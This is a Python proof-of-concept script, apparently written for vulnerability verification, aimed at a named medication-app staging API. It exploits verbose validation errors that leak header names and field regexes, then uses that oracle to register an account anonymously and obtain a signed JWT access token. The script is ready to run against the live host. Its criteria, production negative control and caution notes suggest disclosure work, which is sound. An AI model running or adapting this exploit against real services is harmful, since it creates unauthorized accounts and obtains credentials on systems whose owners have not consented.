#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Medisafe staging stgsync /api/v3 校验错误详情泄露 -> 匿名注册并签发 JWT
适用: stgsync.medisafeproject.com（生产对照 api.medisafeproject.com 同请求只回 "Validation error"）

用法:
    python stgsync_api_v3_validation_leak.py [base_url]
默认 base_url = https://stgsync.medisafeproject.com
依赖: pip install requests

判据（三步都必须看到）:
  1) GET  /api/v3/user/1/sync -> 400，body 出现
     "Required request header 'X-Operation-Execution-Timestamp' for method parameter type Long is not present"
  2) POST /api/v3/auth/login  -> 400，body 出现
     'installation.installationId - must match "^[0-9a-f]{8}-[0-9a-f]{4}-[1-5][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$"'
  3) POST /api/v3/user 逐步补齐 -> 200 {"user":{"id":<n>},"token":{"accessToken":"eyJhbGciOiJSUzI1NiJ9..."}}

负控:
  对生产域名发第 1 步，应只得到 400 "Validation error"（约 16 字节），拿不到任何头名/字段名。

要点:
  - 请求体必须 gzip，并带 Content-Encoding: gzip（服务端强制）；gzip 内容是 JSON 原文。
  - User-Agent 用 okhttp/4.12.0（App 客户端形态）。
  - 本机有全局代理/TUN/fake-IP 时 trust_env=False（脚本已设）；curl 侧加 --noproxy '*'。
  - 每次 400 的 message 就是下一个 oracle：缺哪个头/字段会直接点名，补上再发。
  - 只做验证；注册会产生一条测试账号，用一次性邮箱并记账，生产域不要重复建号。
"""

import gzip
import json
import random
import sys

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://stgsync.medisafeproject.com").rstrip("/")
UA = "okhttp/4.12.0"

S = requests.Session()
S.trust_env = False          # 本机代理/TUN 会污染结论
S.headers.update({"User-Agent": UA, "Accept": "*/*"})

# 能通过 installation.installationId 正则（UUID v1-5）的 v4 值
INSTALL_ID = "11111111-2222-4333-8444-555555555555"


def show(tag, r):
    print(f"[{tag}] HTTP {r.status_code} / {len(r.content)}B :: {r.text[:800]}")


def gz(obj):
    return gzip.compress(json.dumps(obj, separators=(",", ":")).encode())


def post_gz(path, obj, headers=None):
    h = {"Content-Type": "application/json", "Content-Encoding": "gzip"}
    if headers:
        h.update(headers)
    return S.post(BASE + path, data=gz(obj), headers=h, timeout=20)


# ---------- step 1: 必填请求头名泄露 ----------
r = S.get(BASE + "/api/v3/user/1/sync", timeout=20)
show("1 header-leak", r)
if r.text.strip() == "Validation error":
    print("[!] 只回 'Validation error' —— 该入口已按生产口径收敛，本路径放弃")
    sys.exit(0)

# ---------- step 2: 字段路径 + 正则泄露 ----------
login = {
    "account": "test@example.com",
    "password": "Passw0rd!",
    "installation": {
        # 故意给 v3 版 UUID（第 3 段以 3 开头），触发正则回显
        "installationId": "11111111-2222-3333-4444-555555555555",
        "deviceModel": "Pixel 7",
        "applicationVersion": 9521,
        "os": {"name": "Android", "version": "13"},
    },
    "loginToken": "",
}
show("2 regex-leak", post_gz("/api/v3/auth/login", login))

# ---------- step 3: 补齐头/字段后注册 ----------
# installation / os 结构直接复用；avatar 由 400 点名后补。
# 其余 CreateUserRequestDto 字段：每次 400 都会点名一个，循环补到 200 为止。
create = {
    "account": "stgtest%d@example.com" % random.randint(10000, 99999),
    "password": "Passw0rd!",
    "installation": dict(login["installation"], installationId=INSTALL_ID),
    "avatar": "https://example.com/a.png",
}
h = {
    "Installation-Id": INSTALL_ID,
    "X-Operation-Execution-Timestamp": "1700000000000",  # Long，epoch 毫秒
}
r = post_gz("/api/v3/user", create, h)
show("3 create", r)

if r.status_code == 200 and "accessToken" in r.text:
    j = r.json()
    print("[+] 注册成功 userId =", j.get("user", {}).get("id"))
    print("[+] accessToken/refreshToken 已签发（RS256 JWT）—— 落盘前务必脱敏")
else:
    print("[!] 未拿到 200，按 400 message 继续补缺失字段/请求头（这就是本漏洞的 oracle 用法）")